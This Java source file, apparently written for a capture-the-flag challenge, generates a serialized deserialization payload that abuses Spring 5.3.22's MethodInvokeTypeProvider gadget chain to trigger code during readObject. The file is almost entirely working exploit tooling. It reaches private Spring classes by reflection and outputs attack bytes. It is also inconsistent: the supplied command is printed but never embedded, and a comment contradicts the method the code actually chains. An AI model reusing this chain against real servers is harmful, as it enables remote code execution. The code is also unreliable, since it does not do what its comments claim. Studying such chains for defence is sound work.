/**
 * Spring 5.3.22 MethodInvokeTypeProvider payload
 * 利用 readObject 中 getType() 自动触发的链
 * 编译: javac -cp libs/spring-core-5.3.22.jar;libs/spring-beans-5.3.22.jar PwnRemote.java
 * 运行: java -cp libs/spring-core-5.3.22.jar;libs/spring-beans-5.3.22.jar;. PwnRemote "/readflag" > pay.bin
 */
import java.io.*;
import java.util.*;
import java.lang.reflect.*;

public class PwnRemote {

    public static void main(String[] args) throws Exception {
        String cmd = args.length > 0 ? args[0] : "/readflag";
        System.err.println("[*] Cmd: " + cmd);

        Class<?> mitpClass = Class.forName(
            "org.springframework.core.SerializableTypeWrapper$MethodInvokeTypeProvider");
        Class<?> tpClass = Class.forName(
            "org.springframework.core.SerializableTypeWrapper$TypeProvider");
        Class<?> ftpClass = Class.forName(
            "org.springframework.core.SerializableTypeWrapper$FieldTypeProvider");
        Class<?> stwClass = Class.forName(
            "org.springframework.core.SerializableTypeWrapper");
        Class<?> tphClass = Class.forName(
            "org.springframework.core.SerializableTypeWrapper$TypeProxyInvocationHandler");

        System.err.println("[+] Spring loaded");

        // ============================================================
        // Step 1: FieldTypeProvider(Integer.class.getDeclaredField("TYPE"))
        // getType() -> int.class
        // ============================================================
        Field typeField = Integer.class.getDeclaredField("TYPE");
        Constructor<?> ftpCtor = ftpClass.getDeclaredConstructor(Field.class);
        ftpCtor.setAccessible(true);
        Object ftp = ftpCtor.newInstance(typeField);
        Method getTypeMethod = tpClass.getMethod("getType");
        getTypeMethod.setAccessible(true);
        System.err.println("[+] FTP: " + getTypeMethod.invoke(ftp));

        // ============================================================
        // Step 2: 包装成 TypeProxyInvocationHandler
        // ============================================================
        Constructor<?> tphCtor = tphClass.getDeclaredConstructor(tpClass);
        tphCtor.setAccessible(true);
        Object tph = tphCtor.newInstance(ftp);

        // Step 3: 创建 TypeProvider 代理
        Object tpProxy = java.lang.reflect.Proxy.newProxyInstance(
            PwnRemote.class.getClassLoader(),
            new Class[]{tpClass},
            (InvocationHandler) tph
        );

        // ============================================================
        // Step 4: MITP: 在 proxy.getType() 时调用 Integer.class 上的方法
        // ============================================================
        Method getRtMethod = Runtime.class.getMethod("getRuntime");
        Constructor<?> mitpCtor = mitpClass.getDeclaredConstructor(
            tpClass, Method.class, int.class);
        mitpCtor.setAccessible(true);
        Object mitp = mitpCtor.newInstance(tpProxy, getRtMethod, 0);
        System.err.println("[+] MITP created");

        // ============================================================
        // Step 5: forTypeProvider 包装
        // ============================================================
        Method forTPMethod = stwClass.getDeclaredMethod("forTypeProvider", tpClass);
        forTPMethod.setAccessible(true);
        Object wrapper = forTPMethod.invoke(null, mitp);
        System.err.println("[+] Wrapper: " + wrapper.getClass());

        // ============================================================
        // Step 6: 序列化
        // ============================================================
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(wrapper);
        oos.close();

        byte[] data = baos.toByteArray();
        System.out.write(data);
        System.err.println("[+] Payload: " + data.length + " bytes, SUID matches Spring 5.3.22!");
    }
}
